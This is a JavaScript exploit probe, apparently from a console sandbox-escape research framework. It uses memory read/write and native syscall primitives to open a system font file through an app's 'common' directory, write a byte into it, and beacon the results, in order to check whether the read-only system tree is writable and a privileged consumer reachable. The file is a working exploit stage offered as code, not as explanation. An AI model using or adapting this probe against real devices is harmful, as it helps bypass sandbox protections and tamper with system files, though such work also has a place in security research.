// probe279 — can the sandbox WRITE into the system tree via <app>/common?
// R0: randomized_path -> app dir name
// R1: open("<app>/common/font/SST-Roman.otf", O_WRONLY) -> fd
// R2: pwrite(fd, "A", 1, 0x100); close(fd)
// If open+pwrite succeed, the system tree is writable through the union/COW
// (the "file the sandbox should block"), and a privileged consumer becomes
// reachable. A failure is EROFS/EACCES and the lane is closed.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P279_pbuf = 0, P279_lenp = 0, P279_msg = 0;
let P279_open = -2, P279_write = -2, P279_close = -2, P279_path = '';

function P279_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P279_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P279_pbuf = malloc(0x100);
  P279_lenp = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(P279_pbuf + i, 0);
  write64(P279_lenp, 0x100);
  P279_msg = P279_str('A');
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: t.errno_fn - OFFSETS.lk_errno + 0x1c200, args: [0, P279_pbuf, P279_lenp], tag: 'rpath' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const base = native_context.stage.backing;
  if (round === 1) {
    let name = '';
    for (let i = 0; i < 0x100; i++) {
      const c = stage_view.getUint8(P279_pbuf - base + i);
      if (c === 0) break;
      name += String.fromCharCode(c);
    }
    P279_path = name + '/common/font/SST-Roman.otf';
    const p = P279_str(P279_path);
    return [
      { rax: 5, address: t.syscall_wrapper, args: [p, 1, 0], tag: 'open' }, // O_WRONLY
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P279_prev(1);
  const fd = fdN === null ? -1 : Number(fdN);
  return [
    { rax: 476, address: t.syscall_wrapper, args: [fd, P279_msg, 1, 0x100], tag: 'pwrite' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() {
  const round = globalThis.POC_ROUND;
  if (round === 1) P279_open = P279_prev(1) === null ? -2 : Number(P279_prev(1));
  if (round === 2) { P279_write = P279_prev(1) === null ? -2 : Number(P279_prev(1)); P279_close = P279_prev(2) === null ? -2 : Number(P279_prev(2)); }
  return round + 1 >= 3;
}
function poc_finish() {
  beacon('P279', `path=${P279_path}|open=${P279_open}|write=${P279_write}|close=${P279_close}`);
}
